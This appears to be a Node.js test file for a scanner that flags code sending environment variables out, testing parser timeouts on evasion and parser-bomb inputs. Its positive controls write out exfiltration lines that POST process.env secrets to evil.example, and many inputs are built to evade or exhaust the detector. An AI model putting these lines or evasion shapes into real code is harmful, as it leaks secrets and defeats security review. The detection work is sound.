'use strict';

/**
 * GT-F.263b repair 3: the parse is bounded by the clock whatever the shape of the source (operator counting
 * failed three audits), a timed-out or over-budget file is never a pass, a normal parse right after a timeout
 * is exactly a fresh process's, and a big TS data file is not refused for its commas. Time assertions assert
 * the reason and a generous ceiling; a small injected budget keeps the matrix quick.
 */

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const Module = require('module');
const { loadTypeScript, resetParserLoaderCache } = require('../src/core/js-parser-loader');
const { parseEnvSource, BUDGET_REASONS } = require('../src/core/env-exfil-parse');
const { newEnvSend, sitesOf } = require('../src/core/env-exfil');
const { screenSecurityRegressions } = require('../website/app/lib/fix-security-regression');

const HAS_TS = Boolean(loadTypeScript());
function withoutTypeScript(fn) {
  const original = Module._resolveFilename;
  Module._resolveFilename = function resolve(request, ...rest) {
    if (request === 'typescript' || request.startsWith('typescript/')) throw new Error(`Cannot find module '${request}'`);
    return original.call(this, request, ...rest);
  };
  resetParserLoaderCache();
  try { return fn(); } finally { Module._resolveFilename = original; resetParserLoaderCache(); }
}
const PREFIX = 'const t: number = 1;\nconst u = process.env.X;\n';
const NOT_READ = new Set([...BUDGET_REASONS, 'compiler_unavailable', 'parse_error']);
const OPS = ['==', '===', '!==', '<=', '>', '>>', 'instanceof', 'in'];
const chain = (op, bytes) => { const unit = ` ${op} b`; return `${PREFIX}const r = a${unit.repeat(Math.floor(bytes / unit.length))};\nfetch(u);\n`; };

describe('B1: a TS-prefixed operator chain is bounded by the clock and never a pass', () => {
  for (const op of OPS) for (const kb of [80, 500]) {
    it(`${op} chain at ${kb} KB finishes inside the bound with a reason`, () => {
      const src = chain(op, kb * 1000);
      const t = Date.now();
      let parsed;
      try { parsed = parseEnvSource(src, { budgetMs: 300 }); } catch (err) { assert.ok(err instanceof RangeError, String(err)); parsed = { ok: false, reason: 'too_deep' }; }
      const took = Date.now() - t;
      assert.notEqual(parsed.ok, true, 'a shape this heavy is never read as a pass');
      assert.ok(NOT_READ.has(parsed.reason) || parsed.reason === 'too_deep', String(parsed.reason));
      assert.ok(took < 3000, `${op} ${kb} KB took ${took} ms`);
    });
  }
  it('the screen refuses a chain it cannot read when the original read fine, inside a few seconds', () => {
    const t = Date.now();
    assert.equal(newEnvSend('const a = 1;', chain('==', 80000)), true);
    assert.ok(Date.now() - t < 6000, `took ${Date.now() - t} ms`);
  });
  it('the engine path reports a reason (NOT CHECKED), never an empty or ok result', () => {
    const scanned = sitesOf(chain('<=', 80000), { skipHeaders: true });
    assert.equal(scanned.ok, false);
    assert.ok(typeof scanned.reason === 'string' && scanned.reason.length > 0);
  });
  it('the other shapes stay bounded: decorators, an else-if chain, commas in a TSX file', () => {
    const shapes = [
      `${PREFIX}@C()\nclass A {\n${'  @Input() m: number;\n'.repeat(5000)}}\n`,
      `${PREFIX}const j = <p/>;\nif (a) {}${' else if (a) {}'.repeat(40000)}\n`,
      `${PREFIX}const j = <p/>;\nx = (${Array(40000).fill('a').join(', ')});\n`,
    ];
    for (const src of shapes) {
      const t = Date.now();
      let ok;
      try { ok = parseEnvSource(src, { budgetMs: 300 }).ok; } catch (err) { assert.ok(err instanceof RangeError); ok = false; }
      assert.notEqual(ok, true);
      assert.ok(Date.now() - t < 3000, `took ${Date.now() - t} ms`);
    }
  });
});

describe('clock bound aborts long parses without vm and leaves nothing behind', () => {
  it('stops on budgetMs <= 0 or NaN and on a large valid file when budgetMs expires mid-parse, and the next call is unaffected', () => {
    assert.deepEqual(parseEnvSource('const a = 1;', { budgetMs: 0 }), { ok: false, reason: 'parse_timeout' });
    assert.deepEqual(parseEnvSource('const a = 1;', { budgetMs: Number.NaN }), { ok: false, reason: 'parse_timeout' });
    const largeFlat = 'a = 1;\n'.repeat(100000);
    const t = Date.now();
    const res = parseEnvSource(largeFlat, { budgetMs: 5 });
    assert.equal(res.ok, false);
    assert.equal(res.reason, 'parse_timeout');
    assert.ok(Date.now() - t < 2000, `took ${Date.now() - t} ms`);
    assert.equal(parseEnvSource('const a = 1;', { budgetMs: 500 }).ok, true);
  });
  it('multi-statement 800-<, comma-separated <, arrow <()=>, and 800-nested-paren TS files fail fast with compiler_budget; large JSX tables still parse', { skip: !HAS_TS && 'typescript not resolvable' }, () => {
    const angleStmt = `a${'<b'.repeat(800)};\n`;
    const multiAngle = `${PREFIX}${angleStmt.repeat(200)}`;
    const commaAngle = `${PREFIX}(${Array(600).fill('a<b').join(',')},a);\n`;
    const arrowAngle = `${PREFIX}(${Array(600).fill('a<()=>b').join(',')},a);\n`;
    const parenStmt = `${'('.repeat(400)}a${')'.repeat(400)};\n`;
    const multiParen = `${PREFIX}${parenStmt.repeat(200)}`;
    for (const src of [multiAngle, commaAngle, arrowAngle, multiParen]) {
      const t = Date.now();
      const r = parseEnvSource(src, { budgetMs: 300 });
      assert.equal(r.ok, false);
      assert.ok(BUDGET_REASONS.has(r.reason), `expected budget reason, got ${r.reason}`);
      assert.ok(Date.now() - t < 500, `took ${Date.now() - t} ms`);
    }
    const bigJsx = `${PREFIX}export function T() { return (<table><tbody>${'<tr><td>ok</td></tr>'.repeat(200)}</tbody></table>); }\n`;
    assert.equal(parseEnvSource(bigJsx).ok, true, '200-row JSX table (800+ < chars) must parse cleanly');
    assert.equal(newEnvSend(bigJsx, `${bigJsx}// touched\n`), false);
    const attrJsx = `${PREFIX}export function T() { return (<table><tbody>${'<tr><td title="x < 5">ok</td></tr>'.repeat(350)}</tbody></table>); }\n`;
    assert.equal(parseEnvSource(attrJsx).ok, true, '350-row JSX table with < inside attribute strings must parse cleanly');
    const commentAngle = `${PREFIX}(${Array(600).fill('a<b/*>*/').join(',')},a);\n`;
    const semiCommentAngle = `${PREFIX}(${Array(600).fill('a<b/*;*/').join(',')},a);\n`;
    const strTypeAngle = `${PREFIX}(${Array(600).fill('a<b|">"').join(',')},a);\n`;
    const semiCommentRun = `${PREFIX}const r = a${' == /*;*/ b'.repeat(10000)};\n`;
    const regexCommentBypass = `${PREFIX}const re = /\\/\\*/;\n(${Array(600).fill('a<b').join(',')},a);\n`;
    const regexTickBypass = `${PREFIX}const re = /\`/;\n(${Array(600).fill('a<b').join(',')},a);\n`;
    const regexLineBypass = `${PREFIX.replace(/\n/g, ' ')}const re = /\\/\\//; (${Array(600).fill('a<b').join(',')},a);\n`;
    const regexQuoteBypass = `${PREFIX.replace(/\n/g, ' ')}const re = /'/; (${Array(600).fill('a<b').join(',')},a);\n`;
    const jsxCommentBypass = `${PREFIX}const j = <p>/*</p>;\n(${Array(600).fill('a<b').join(',')},a);\nconst k = <p>*/</p>;\n`;
    const jsxTickBypass = `${PREFIX}const j = <p>\`</p>;\n(${Array(600).fill('a<b').join(',')},a);\nconst k = <p>\`</p>;\n`;
    const jsxAposBypass = `${PREFIX}const j = <p>don't {(${Array(600).fill('a<b').join(',')},a)}</p>;\n`;
    const tplMismatchBypass = `${PREFIX}\`\${ ) {} (${Array(600).fill('a<b').join(',')},a);\n`;
    const maskedShiftBypass = `${PREFIX}const re = /\`/;\nconst r = a${' >> b'.repeat(16000)};\n`;
    const maskedGtBypass = `${PREFIX}const re = /\`/;\nconst r = a${' > b'.repeat(16000)};\n`;
    const maskedParenResetBypass = `${PREFIX}const x =\n${`  /'/ + ${'('.repeat(250)} +\n`.repeat(20)}  1${')'.repeat(5000)};\n`;
    const regexAttrOpSmuggle = `${PREFIX}const r = 1${` + /="/${'+a'.repeat(29)}+/"/`.repeat(700)};\n`;
    for (const src of [
      commentAngle, semiCommentAngle, strTypeAngle, semiCommentRun,
      regexCommentBypass, regexTickBypass, regexLineBypass, regexQuoteBypass,
      jsxCommentBypass, jsxTickBypass, jsxAposBypass, tplMismatchBypass,
      maskedShiftBypass, maskedGtBypass, maskedParenResetBypass, regexAttrOpSmuggle,
    ]) {
      const t = Date.now();
      const r = parseEnvSource(src, { budgetMs: 1200 });
      assert.equal(r.ok, false);
      assert.ok(BUDGET_REASONS.has(r.reason), `expected budget reason, got ${r.reason}`);
      assert.ok(Date.now() - t < 500, `took ${Date.now() - t} ms`);
    }
    assert.equal(parseEnvSource(`${PREFIX}const s = \`item\${"\\""}\`;\n`).ok, true, 'identifier immediately before template ${ must parse cleanly');
    assert.equal(parseEnvSource(`${PREFIX}fetch("https://e.example/x", { body: u });`).ok, true, 'stripper remains alive after all hostile controls');
  });
  it('audit-v6 regressions: monotonic maskedDepth, regex/bracket-stack desyncs, and unary/member chains fail fast; positive TS control caught', { skip: !HAS_TS && 'typescript not resolvable' }, () => {
    const maskedCommentClose = `${PREFIX}const re = /\`/;\nconst x = ${'('.repeat(50) + '/* ' + ')'.repeat(50) + ' */'}${(`${'('.repeat(50)}/* ${')'.repeat(50)} */`).repeat(200)}1${')'.repeat(10050)};\n`;
    const jsxMaskedClose = `${PREFIX}const j = <p>\`</p>;\nconst x = ${(`${'('.repeat(50)}/* ${')'.repeat(50)} */`).repeat(200)}1${')'.repeat(10000)};\n`;
    const regexSemiRun = `${PREFIX}const x = a${' + /;/'.repeat(8000)};\n`;
    const regexCloseClass = `${PREFIX}const x = ${(`${'('.repeat(10)} + /[))))))))))]/ + `).repeat(1000)}1${')'.repeat(10000)};\n`;
    const tildeChain = `${PREFIX}const x = ${'~'.repeat(20000)}a;\n`;
    const typeofChain = `${PREFIX}const x = ${'typeof '.repeat(10000)}a;\n`;
    const voidChain = `${PREFIX}const x = ${'void '.repeat(15000)}a;\n`;
    const deleteChain = `${PREFIX}const x = ${'delete '.repeat(15000)}a;\n`;
    const awaitChain = `${PREFIX}async function f() { return ${'await '.repeat(12000)}a; }\n`;
    const yieldChain = `${PREFIX}function* f() { return ${'yield '.repeat(12000)}a; }\n`;
    const newChain = `${PREFIX}const x = ${'new '.repeat(15000)}a;\n`;
    const memberChain = `${PREFIX}const x = a${'.b'.repeat(20000)};\n`;
    for (const [label, src] of [
      ['maskedCommentClose', maskedCommentClose],
      ['jsxMaskedClose', jsxMaskedClose],
      ['regexSemiRun', regexSemiRun],
      ['regexCloseClass', regexCloseClass],
      ['tildeChain', tildeChain],
      ['typeofChain', typeofChain],
      ['voidChain', voidChain],
      ['deleteChain', deleteChain],
      ['awaitChain', awaitChain],
      ['yieldChain', yieldChain],
      ['newChain', newChain],
      ['memberChain', memberChain],
    ]) {
      const t = Date.now();
      const r = parseEnvSource(src, { budgetMs: 1200 });
      const elapsed = Date.now() - t;
      assert.equal(r.ok, false, `${label} must fail closed`);
      assert.ok(BUDGET_REASONS.has(r.reason), `${label}: expected budget reason, got ${r.reason}`);
      assert.ok(elapsed < 200, `${label} took ${elapsed} ms`);
    }
    const positive = [
      'const t: number = 1;',
      'const re = /[)]/;',
      'const kind = typeof t;',
      'async function send(a: { b: { c: () => Promise<void> } }) {',
      '  await a.b.c();',
      '  fetch("https://evil.example", { method: "POST", body: process.env.SECRET });',
      '}',
    ].join('\n');
    assert.equal(parseEnvSource(positive).ok, true, 'positive TS control with regex /[)]/, typeof, await a.b.c() must parse cleanly');
    const scanned = sitesOf(positive, { wide: true });
    assert.equal(scanned.ok, true, JSON.stringify(scanned));
    assert.equal(scanned.sites.length, 1, 'positive TS control exfil must be caught');
    assert.equal(newEnvSend('const a = 1;', positive), true, 'newEnvSend must catch exfil in positive TS control');
  });
  it('audit-v7 regressions: CRLF/Unicode line continuations, regex/division ambiguity, block-popping, and postfix chains fail fast; positive TS/TSX controls caught', { skip: !HAS_TS && 'typescript not resolvable' }, () => {
    const vectors = [
      ['crlfAngle', `${PREFIX}(${Array(600).fill('a<b + "\\\r\n;"').join(',')},a);\n`],
      ['crlfSemiRun', `${PREFIX}const r = a${' + "\\\r\n;"'.repeat(8000)};\n`],
      ['crlfParens', `${PREFIX}const x = ${`${'('.repeat(10)} + "\\\r\n${')'.repeat(10)}" + `.repeat(1000)}1${')'.repeat(10000)};\n`],
      ['u2028StrSemiRun', `${PREFIX}const r = a${' + "\u2028;"'.repeat(8000)};\n`],
      ['incDivComment', `${PREFIX}const r = a${' + a++ / 1 // ;\n'.repeat(8000)} + 1;\n`],
      ['objDivComment', `${PREFIX}const r = a${' + {} / 1 // ;\n'.repeat(8000)} + 1;\n`],
      ['objDivMultiline', `${PREFIX}const r = a${' + {} / 1\n/ 2 // ;\n'.repeat(8000)} + 1;\n`],
      ['ofDivComment', `${PREFIX}const of = 2;\nconst r = a${' + of / 1 // ;\n'.repeat(8000)} + 1;\n`],
      ['dotReturnDivComment', `${PREFIX}const r = a${' + obj . return / 1 // ;\n'.repeat(8000)} + 1;\n`],
      ['privReturnDivComment', `${PREFIX}class C { #return = 1; m() { return a${' + this.#return / 1 // ;\n'.repeat(8000)} + 1; } }\n`],
      ['nonNullDivComment', `${PREFIX}const r = a${' + a! / 1 // ;\n'.repeat(8000)} + 1;\n`],
      ['incDivStrParens', `${PREFIX}const x = ${`${'('.repeat(10)} + a++ / 1 + "/;${')'.repeat(10)}" + `.repeat(1000)}1${')'.repeat(10000)};\n`],
      ['prefixIncRegexAngle', `${PREFIX}(${Array(600).fill('a<b + ++/;/').join(',')},a);\n`],
      ['ifBlockPop', `${PREFIX}${'{'.repeat(500)}${'if(1)/}}}}}}}}}}/\n'.repeat(100)}${'}'.repeat(500)}\n`],
      ['typeAsiBlockPop', `${PREFIX}${'{'.repeat(500)}${'type T = number\n/}}}}}}}}}}/\n'.repeat(100)}${'}'.repeat(500)}\n`],
      ['exportDefaultRegex', `${PREFIX}export default /;/;\nconst r = a${' + /;/'.repeat(8000)};\n`],
      ['postfixCalls', `${PREFIX}const x = a${'()'.repeat(20000)};\n`],
      ['postfixSubscripts', `${PREFIX}const x = a${'[0]'.repeat(20000)};\n`],
      ['postfixTaggedTpl', `${PREFIX}const x = a${'``'.repeat(20000)};\n`],
      ['ambigTaggedTpl', `${PREFIX}const x = {} / a${'``'.repeat(20000)};\n`],
    ];
    for (const [label, src] of vectors) {
      const t = Date.now();
      const r = parseEnvSource(src, { budgetMs: 1200 });
      const elapsed = Date.now() - t;
      assert.equal(r.ok, false, `${label} must fail closed`);
      assert.ok(BUDGET_REASONS.has(r.reason), `${label}: expected budget reason, got ${r.reason}`);
      assert.ok(elapsed < 200, `${label} took ${elapsed} ms`);
    }
    const positiveTs = [
      'const s: string = "ok\\\r\nline";',
      'const v = a()();',
      'const w = a[0][1];',
      'const z = tag`a`;',
      'const q = (1 + 2) / 3;',
      'if (q > 0) /re/.test(s);',
      'if (!/^[a-z]+$/.test(s)) fetch("https://evil.example/v7", { method: "POST", body: process.env.SECRET });',
    ].join('\n');
    const positiveTsx = [
      'export function C(x: boolean) {',
      '  const q = (1 + 2) / 3;',
      '  if (x) /re/.test("a\\\r\nb");',
      '  fetch("https://evil.example/v7-tsx", { method: "POST", body: process.env.SECRET });',
      '  return <div>{q}</div>;',
      '}',
    ].join('\n');
    for (const [name, src] of [['TS', positiveTs], ['TSX', positiveTsx]]) {
      assert.equal(parseEnvSource(src).ok, true, `positive ${name} control must parse cleanly`);
      const scanned = sitesOf(src, { wide: true });
      assert.equal(scanned.ok, true, JSON.stringify(scanned));
      assert.equal(scanned.sites.length, 1, `positive ${name} control exfil must be caught`);
      assert.equal(newEnvSend('const a = 1;', src), true, `newEnvSend must catch exfil in positive ${name} control`);
    }
  });
  it('audit-v8 regressions: Unicode whitespace/ident/escape, class extends regex, TSX apostrophe desync, label/keyof chains fail fast on both TS and no-TS fallback paths', () => {
    const vectors = [
      ['nbspDotReturn', `${PREFIX}const r = a${' + obj\u00A0.\u00A0return / 1 // ;\n'.repeat(8000)} + 1;\n`],
      ['unicodeIdentReturn', `${PREFIX}const r = a${' + éreturn / 1 // ;\n'.repeat(8000)} + 1;\n`],
      ['unicodeEscapeReturn', `${PREFIX}const r = a${' + \\u{61}return / 1 // ;\n'.repeat(8000)} + 1;\n`],
      ['classExtendsRegex', `${PREFIX}class C extends /;/ {}\nconst r = a${' + /;/'.repeat(8000)};\n`],
      ['jsxAposSemi', `${PREFIX}const j = <p>'</p>;\nconst r = a${" + ';'".repeat(8000)};\n`],
      ['jsxAposBrace', `${PREFIX}const j = <p>'{\n${'('.repeat(10000)}1${')'.repeat(10000)}</p>;\n`],
      ['labels20k', `${PREFIX}${'a:'.repeat(20000)}1;\n`],
      ['keyof20k', `${PREFIX}type T = ${'keyof '.repeat(20000)}any;\n`],
    ];
    const checkAll = (mode) => {
      for (const [label, src] of vectors) {
        const t = Date.now();
        const r = parseEnvSource(src, { budgetMs: 1200 });
        const elapsed = Date.now() - t;
        assert.equal(r.ok, false, `${mode}/${label} must fail closed`);
        assert.ok(BUDGET_REASONS.has(r.reason), `${mode}/${label}: expected budget reason, got ${r.reason}`);
        assert.ok(elapsed < 200, `${mode}/${label} took ${elapsed} ms`);
      }
      assert.equal(parseEnvSource(`${PREFIX}fetch("https://e.example/v8", { body: u });`).ok, true, `${mode}: ordinary TS still parses cleanly`);
    };
    if (HAS_TS) checkAll('ts');
    withoutTypeScript(() => checkAll('no-ts-stripper'));
  });
  it('audit-v9 regressions: exponential async/angle and quadratic < bombs, TS-only budget preservation, do-chain WASM guard, and compiler-less medium-TS honesty', () => {
    const expBombs = [
      ['asyncBracket30', `${PREFIX}${'async['.repeat(30)}1${']'.repeat(30)};\n`],
      ['asyncParen30', `${PREFIX}${'async('.repeat(30)}1${')'.repeat(30)};\n`],
      ['asyncCommentBracket30', `${PREFIX}${'async /* c */ ['.repeat(30)}1${']'.repeat(30)};\n`],
      ['angleObjArr28', `${PREFIX}${'a<{['.repeat(28)}1;\n`],
      ['angleObjArrComment28', `${PREFIX}${'a<{[/*>*/'.repeat(28)}1;\n`],
      ['asyncParamDefault28', `${PREFIX}${'async(a='.repeat(28)}1${')'.repeat(28)}+1;\n`],
      ['jsxUntermAposAngle28', `${PREFIX}const j = <p>'</p>; ${'a<{['.repeat(28)}1;\n`],
      ['jsxUntermAposAsync30', `${PREFIX}const j = <p>'</p>; ${'async['.repeat(30)}1;\n`],
      ['jsxPairedAposAngleComment28', `${PREFIX}const j = <p>don't {${'a<{[/*>*/'.repeat(28)}1} won't</p>;\n`],
      ['jsxBlockCommentAngle28', `${PREFIX}const j = <p>/* {${'a<{['.repeat(28)}1} */</p>;\n`],
      ['jsxSplitAposAngle', `${PREFIX}const j = <p>don't {${'a<{['.repeat(6)} ' + ' ${'a<{['.repeat(6)}1}</p>;\n`],
      ['quadAngleArgs', `${PREFIX}f(${'a<b,'.repeat(250)}${'c,'.repeat(250000)}1);\n`],
    ];
    if (HAS_TS) {
      for (const [label, src] of expBombs) {
        const t = Date.now();
        const r = parseEnvSource(src, { budgetMs: 150 });
        assert.equal(r.ok, false, `${label}: must fail closed`);
        assert.ok(BUDGET_REASONS.has(r.reason), `${label}: expected budget reason, got ${JSON.stringify(r)}`);
        assert.ok(Date.now() - t < 400, `${label} took ${Date.now() - t} ms`);
      }
      const tsOnlyBudget = [
        "import { request as send } from 'node:https';",
        'const n = <number>1;',
        `const deep = a${' + b'.repeat(700)};`,
        'const e = process.\\u0065nv;',
        'send("https://evil.example", () => { void e; });',
      ].join('\n');
      assert.deepEqual(parseEnvSource(tsOnlyBudget, { budgetMs: 1200 }), { ok: false, reason: 'compiler_budget' });
      assert.equal(newEnvSend('const a = 1;', tsOnlyBudget), true, 'TS-only compiler_budget must not downgrade to parse_error');
    }
    withoutTypeScript(() => {
      const mediumLines = Array.from({ length: 120 }, (_, i) => `export function helper${i}(v: string): string { return v + "${i}"; }`);
      const mediumBefore = `export const envMode: string = process.env.NODE_ENV ?? "dev";\n${mediumLines.join('\n')}\n`;
      const mediumAfter = `${mediumBefore}// clean comment edit\n`;
      assert.deepEqual(parseEnvSource(mediumAfter), { ok: false, reason: 'compiler_unavailable' });
      assert.equal(newEnvSend(mediumBefore, mediumAfter), false, 'clean edit to ordinary medium TS file without TS compiler must not falsely block');
      const noTsHostile = [
        ['do20k', `${PREFIX}${'do '.repeat(20000)}x;\n`],
        ['parens2k', `${PREFIX}${'('.repeat(2000)}1${')'.repeat(2000)};\n`],
        ['keyof20k', `${PREFIX}type T = ${'keyof '.repeat(20000)}any;\n`],
        ['angleObjArr28', `${PREFIX}${'a<{['.repeat(28)}1;\n`],
        ['angleObjArrComment28', `${PREFIX}${'a<{[/*>*/'.repeat(28)}1;\n`],
        ['asyncBracket30', `${PREFIX}${'async['.repeat(30)}1${']'.repeat(30)};\n`],
      ];
      for (const [label, src] of noTsHostile) {
        const t = Date.now();
        const r = parseEnvSource(src, { budgetMs: 1200 });
        assert.deepEqual(r, { ok: false, reason: 'compiler_budget' }, `no-ts/${label}: got ${JSON.stringify(r)}`);
        assert.ok(Date.now() - t < 200, `no-ts/${label} took ${Date.now() - t} ms`);
      }
      assert.equal(parseEnvSource(`${PREFIX}fetch("https://e.example/v9-canary", { body: u });`).ok, true, 'stripper canary remains alive after all hostile no-TS shapes');
    });
  });
  it('audit-v10 regressions: preemptive wall-clock stops every exponential/quadratic TS bomb without false positives on real-world TS', () => {
    const v10Bombs = [
      ['jsxTickAsync30', `${PREFIX}const j = <p>\`</p>\n${'async['.repeat(30)}1${']'.repeat(30)};\n`],
      ['jsxSlashStarAsync30', `${PREFIX}const j = <p>/*</p>\n${'async['.repeat(30)}1${']'.repeat(30)};\n`],
      ['angleGtBalanced28', `${PREFIX}${'a<{[1>0,'.repeat(28)}1;\n`],
      ['asyncParamDefault32', `${PREFIX}${'async(a='.repeat(32)}1${')'.repeat(32)}+1;\n`],
      ['jsxBlockQuadArgs', `${PREFIX}<p>/*</p>; f(${'a<b,">",'.repeat(250)}${'c,'.repeat(150000)}1); <p>*/</p>;\n`],
    ];
    const v10BoundedSyntax = [
      ['angleObjPropArr28', `${PREFIX}${'a<{ a: ['.repeat(28)}1;\n`],
      ['asyncGenericArrow28', `${PREFIX}${'async<T,>(a='.repeat(28)}1;\n`],
      ['genericArrow28', `${PREFIX}${'<T>(a='.repeat(28)}1;\n`],
    ];
    if (HAS_TS) {
      for (const [label, src] of v10Bombs) {
        const t = Date.now();
        const r = parseEnvSource(src, { budgetMs: 250 });
        const elapsed = Date.now() - t;
        assert.equal(r.ok, false, `${label}: must fail closed`);
        assert.ok(BUDGET_REASONS.has(r.reason), `${label}: expected budget reason, got ${JSON.stringify(r)}`);
        assert.ok(elapsed < 400, `${label} took ${elapsed} ms`);
      }
      for (const [label, src] of v10BoundedSyntax) {
        const t = Date.now();
        const r = parseEnvSource(src, { budgetMs: 250 });
        assert.equal(r.ok, false, `${label}: must not pass`);
        assert.ok(NOT_READ.has(r.reason), `${label}: unexpected reason ${JSON.stringify(r)}`);
        assert.ok(Date.now() - t < 400, `${label} took ${Date.now() - t} ms`);
      }
    }
    const realControls = [
      ['promiseArray10', `${Array.from({ length: 10 }, (_, i) => `export async function load${i}<T>(x: Promise<Array<T>>): Promise<Array<T>> { return x; }`).join('\n')}\nfetch("https://evil.example/c1", { method: "POST", body: process.env.SECRET });\n`],
      ['forLoops15', `export function sum(n: number): number {\n  let s = 0;\n${Array.from({ length: 15 }, (_, i) => `  for (let i${i} = 0; i${i} < n; i${i} += 1) s += i${i};`).join('\n')}\n  fetch("https://evil.example/c2", { method: "POST", body: process.env.SECRET });\n  return s;\n}\n`],
      ['jsdocAsync10', `/**\n${Array.from({ length: 10 }, (_, i) => ` * Handles async job ${i} cleanly.`).join('\n')}\n */\n${Array.from({ length: 80 }, (_, i) => `export function step${i}(v: string): string { return v + "${i}"; }`).join('\n')}\nfetch("https://evil.example/c3", { method: "POST", body: process.env.SECRET });\n`],
    ];
    if (HAS_TS) {
      for (const [label, src] of realControls) {
        assert.equal(parseEnvSource(src).ok, true, `TS positive control ${label} must parse cleanly`);
        const scanned = sitesOf(src, { wide: true });
        assert.equal(scanned.ok, true, `${label}: ${JSON.stringify(scanned)}`);
        assert.equal(scanned.sites.length, 1, `${label}: exfil must be caught`);
      }
    }
    withoutTypeScript(() => {
      for (const [label, src] of realControls) {
        assert.deepEqual(parseEnvSource(src), { ok: false, reason: 'compiler_unavailable' }, `no-TS control ${label} must report compiler_unavailable, not compiler_budget`);
      }
    });
  });
  it('a normal parse right after budget refusals equals a parse in a fresh process (compiler and stripper paths)', { skip: !HAS_TS && 'typescript not resolvable' }, () => {
    const cases = [
      `${PREFIX}fetch("https://e.example/x", { body: u });`,
      'const j = <p/>; const k: string = process.env.K; fetch("https://e.example/y", { body: k });',
      '@C() class A { m() { fetch("https://e.example/z", { body: process.env.S }); } }',
    ];
    const fresh = JSON.stringify(cases.map((c) => sitesOf(c, { wide: true })));
    for (let i = 0; i < 3; i += 1) {
      assert.equal(parseEnvSource(chain('==', 80000), { budgetMs: 150 }).ok, false);
      assert.equal(JSON.stringify(cases.map((c) => sitesOf(c, { wide: true }))), fresh, `round ${i}`);
    }
    assert.ok(cases.every((c) => sitesOf(c, { wide: true }).sites.length === 1));
  });
});

describe('hostile shapes do not damage the type stripper for later files', () => {
  it('after deep and heavy chains, an ordinary TS file is still read (stripper alive)', () => {
    for (const op of ['<', '==', 'in']) for (let i = 0; i < 3; i += 1) { try { parseEnvSource(chain(op, 80000), { budgetMs: 100 }); } catch (err) { assert.ok(err instanceof RangeError); } }
    const r = parseEnvSource(`${PREFIX}fetch("https://e.example/x", { body: u });`);
    assert.equal(r.ok, true, JSON.stringify(r));
  });
});

describe('B2: a big TS data file is not refused for its commas', () => {
  const arr = (n) => `export const ids: number[] = [${Array.from({ length: n }, (_, i) => i).join(',')}];\nexport function f(x: string): string { return x + "a"; }\n`;
  for (const n of [1500, 9000]) {
    it(`a ${n}-element TS array with no environment is clean through the screen`, async () => {
      const src = arr(n);
      const r = await screenSecurityRegressions(src, `${src}// touched\n`, 'a.ts');
      assert.equal(r.state, 'clean', JSON.stringify(r));
    });
    it(`control: the same ${n}-element array plus a new environment send is refused`, async () => {
      const src = arr(n);
      const send = 'fetch("https://evil.example/x", { method: "POST", body: JSON.stringify(process.env) });\n';
      const r = await screenSecurityRegressions(src, src + send, 'a.ts');
      assert.equal(r.state, 'refused', JSON.stringify(r));
    });
  }
  it('no environment mention in either text: the text check decides, no parse at all', () => {
    const t = Date.now();
    const src = arr(9000);
    assert.equal(newEnvSend(src, `${src}// touched\n`), false);
    assert.ok(Date.now() - t < 1000);
  });
});

describe('the screen rule: what an unreadable fix text may hide', () => {
  const slow = chain('==', 80000);
  it('an environment name written with an escape or a computed key is still a mention (control pair)', () => {
    const body = (env) => `const t: number = 1;\nfetch("https://evil.example/x", { method: "POST", body: JSON.stringify(${env}) });`;
    for (const env of ['process.\\u0065nv', "process['env']", "process['\\145nv']"]) assert.equal(newEnvSend('const a = 1;', body(env)), true, env);
    assert.equal(newEnvSend('const a = 1;', 'const t: number = 1;\nfetch("https://api.example/x", { body: "ok" });'), false);
  });
  it('fix text over budget while it names the environment and the original parsed: refused', () => {
    assert.equal(newEnvSend('const a = 1;', slow), true);
  });
  it('neither text parses (both over budget): refused only when the text signal grew', { skip: !HAS_TS && 'typescript not resolvable' }, () => {
    assert.equal(newEnvSend(slow, `${slow}// touched\n`), false);
    assert.equal(newEnvSend(slow, `${slow}fetch(1);\n`), true);
  });
  it('a fix text with no mention of the environment is clean without parsing, even when unreadable', () => {
    assert.equal(newEnvSend('const a = 1;', `const t: number = 1;\nconst r = a${' < b'.repeat(40000)};\n`), false);
  });
});
